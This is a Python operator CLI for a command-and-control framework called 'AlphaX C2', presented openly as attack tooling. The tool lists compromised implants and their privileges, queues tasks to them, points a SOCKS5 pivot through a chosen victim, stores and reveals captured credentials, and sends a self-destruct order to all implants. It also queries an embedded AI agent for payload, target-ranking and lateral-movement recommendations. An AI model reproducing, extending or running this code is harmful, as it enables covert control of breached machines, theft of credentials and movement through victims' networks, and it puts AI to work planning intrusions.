#!/usr/bin/env python3
"""AlphaX C2 — operator CLI (runs on the server host, talks to the SQLite DB).

Subcommands:
  ls                 list implants with live status
  info <id>          implant detail + recent tasks
  issue <id> <type> [--args JSON]   queue a task
  results [--task T | --implant I --last N]
  socks [--implant I] [--listen H:P]   point the SOCKS5 pivot at an implant
  ai <kind> [--payload JSON]    ask the embedded AI agent
  ai-status [--last N]          recent AI recommendations
  creds [--add --label L --username U --secret S] [--reveal]
  watch                tail structured events
"""
import argparse
import hashlib
import hmac
import json
import os
import sys
import time

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))


def _load():
    sys.path.insert(0, ROOT)
    os.chdir(ROOT)
    from server.config import load as load_cfg
    from server import crypto
    from server.database import Database
    cfg = load_cfg(os.path.join(ROOT, "config", "server.json"))
    key = crypto.derive_master_key(cfg["seed"], b"alphax-salt-v1")
    db = Database(cfg, key)
    return cfg, db


def cmd_ls(args):
    cfg, db = _load()
    expected = cfg["beacon_default_ms"] / 1000.0
    for i in db.list_implants():
        age = time.time() - i["last_seen"]
        status = "ACTIVE" if age < expected * 2 else \
                 ("JITTER" if age < expected * 3 else "MIA")
        print(f'{i["id"]:24} {status:6} '
              f'{str(i.get("hostname","?"))[:18]:18} '
              f'{str(i.get("username","?"))[:18]:18} '
              f'{str(i.get("os","?"))[:26]:26} '
              f'priv={i.get("privileged")} beacons={i.get("beacon_count")} '
              f'last={age:.0f}s')


def cmd_info(args):
    _, db = _load()
    i = db.get_implant(args.id)
    if not i:
        print("no such implant")
        return
    print(json.dumps(i, indent=2, default=str))
    print("--- recent tasks ---")
    for t in db.tasks_for(args.id, limit=10):
        print(f'{t["id"]} {t["type"]:16} {t["status"]:8} '
              f'{time.strftime("%H:%M:%S", time.localtime(t["created_at"]))}')


def cmd_issue(args):
    _, db = _load()
    try:
        a = json.loads(args.args) if args.args else {}
    except Exception as e:
        print("bad --args JSON:", e)
        return
    from server.tasks import issue_task
    try:
        tid = issue_task(db, _load()[0], args.id, args.type, a)
    except ValueError as e:
        print("error:", e)
        return
    print(tid)


def cmd_results(args):
    _, db = _load()
    if args.task:
        t = db.get_task(args.task)
        print(json.dumps(t, indent=2, default=str) if t else "no such task")
        return
    if not args.implant:
        print("need --task or --implant")
        return
    for t in db.tasks_for(args.implant, limit=args.last):
        print(f'--- {t["id"]} {t["type"]} {t["status"]} ---')
        if t.get("result"):
            print("OUT:", json.dumps(t["result"], indent=2)[:2000])
        if t.get("error"):
            print("ERR:", str(t["error"])[:2000])


def cmd_socks(args):
    _, db = _load()
    if args.implant:
        db.set_setting("socks_implant", args.implant)
    if args.listen:
        db.set_setting("socks_listen", args.listen)
    print("socks_implant =", db.get_setting("socks_implant"))
    print("socks_listen  =", db.get_setting("socks_listen",
                                            "127.0.0.1:1080"))
    print("(the C2 server picks this up within ~2s)")


def cmd_ai(args):
    _, db = _load()
    payload = json.loads(args.payload) if args.payload else {}
    rid = db.enqueue_ai(args.kind, payload)
    print("enqueued ai request", rid)
    for _ in range(16):
        time.sleep(0.5)
        recs = [r for r in db.recent_recommendations(200)
                if r["request_id"] == rid]
        if recs:
            for r in recs:
                print(f'[{r["score"]}] {r["recommendation"]}')
                print(f'    why: {r["rationale"]}')
            return
    print("no recommendations yet (is the AI engine running?)")


def cmd_ai_status(args):
    _, db = _load()
    print("queue:", db.ai_stats())
    for r in db.recent_recommendations(args.last):
        print(f'#{r["request_id"]} [{r["score"]}] '
              f'{str(r["recommendation"])[:140]}')


def cmd_creds(args):
    _, db = _load()
    if args.add:
        db.add_credential(args.label, args.username, args.secret, args.source)
        print("stored (AES-256-GCM at rest)")
    else:
        for c in db.list_credentials(reveal=args.reveal):
            print(f'{c["id"]:4} {str(c.get("label",""))[:16]:16} '
                  f'{str(c.get("username",""))[:24]:24} '
                  f'{str(c.get("source",""))[:10]:10} {c.get("secret")}')


def cmd_watch(args):
    _, db = _load()
    last = 0
    try:
        while True:
            for e in db.recent_events(limit=20):
                if e["id"] > last:
                    last = e["id"]
                    ts = time.strftime("%H:%M:%S", time.localtime(e["ts"]))
                    print(f'{ts} {e["level"]:5} '
                          f'{str(e.get("implant_id","-"))[:20]:20} '
                          f'{e["event"]} {e.get("data","")}')
            time.sleep(1)
    except KeyboardInterrupt:
        pass


def cmd_retire(args):
    """Publish a signed retirement file; every implant self-destructs on its
    next retirement poll (<=60s after the next beacon)."""
    cfg, db = _load()
    from server import crypto
    secret = crypto.derive_jwt_secret(cfg["seed"])
    payload = {"retire": True, "issued_at": time.time(),
               "nonce": os.urandom(8).hex(), "reason": args.reason}
    data = json.dumps(payload, separators=(",", ":"), sort_keys=True)
    sig = hmac.new(secret.encode(), data.encode(), hashlib.sha256).hexdigest()
    db.set_setting("retirement", json.dumps({"payload": payload, "sig": sig}))
    print("retirement file published — implants self-destruct on next poll")


def cmd_unretire(args):
    _, db = _load()
    db.set_setting("retirement", "")
    print("retirement file revoked")


def main():
    ap = argparse.ArgumentParser(prog="operator",
                                 description="AlphaX C2 operator CLI")
    sub = ap.add_subparsers(dest="cmd", required=True)

    sub.add_parser("ls").set_defaults(fn=cmd_ls)
    p = sub.add_parser("info"); p.add_argument("id"); p.set_defaults(fn=cmd_info)
    p = sub.add_parser("issue"); p.add_argument("id"); p.add_argument("type")
    p.add_argument("--args", default="{}"); p.set_defaults(fn=cmd_issue)
    p = sub.add_parser("results")
    p.add_argument("--task", default=None); p.add_argument("--implant", default=None)
    p.add_argument("--last", type=int, default=10); p.set_defaults(fn=cmd_results)
    p = sub.add_parser("socks"); p.add_argument("--implant", default=None)
    p.add_argument("--listen", default=None); p.set_defaults(fn=cmd_socks)
    p = sub.add_parser("ai")
    p.add_argument("kind", choices=["payload", "rank", "triage", "lateral", "chat"])
    p.add_argument("--payload", default=None); p.set_defaults(fn=cmd_ai)
    p = sub.add_parser("ai-status"); p.add_argument("--last", type=int, default=15)
    p.set_defaults(fn=cmd_ai_status)
    p = sub.add_parser("retire"); p.add_argument("--reason", default="operator")
    p.set_defaults(fn=cmd_retire)
    sub.add_parser("unretire").set_defaults(fn=cmd_unretire)
    p = sub.add_parser("creds")
    p.add_argument("--add", action="store_true"); p.add_argument("--label", default="")
    p.add_argument("--username", default=""); p.add_argument("--secret", default="")
    p.add_argument("--source", default="manual"); p.add_argument("--reveal", action="store_true")
    p.set_defaults(fn=cmd_creds)
    sub.add_parser("watch").set_defaults(fn=cmd_watch)

    args = ap.parse_args()
    args.fn(args)


if __name__ == "__main__":
    main()
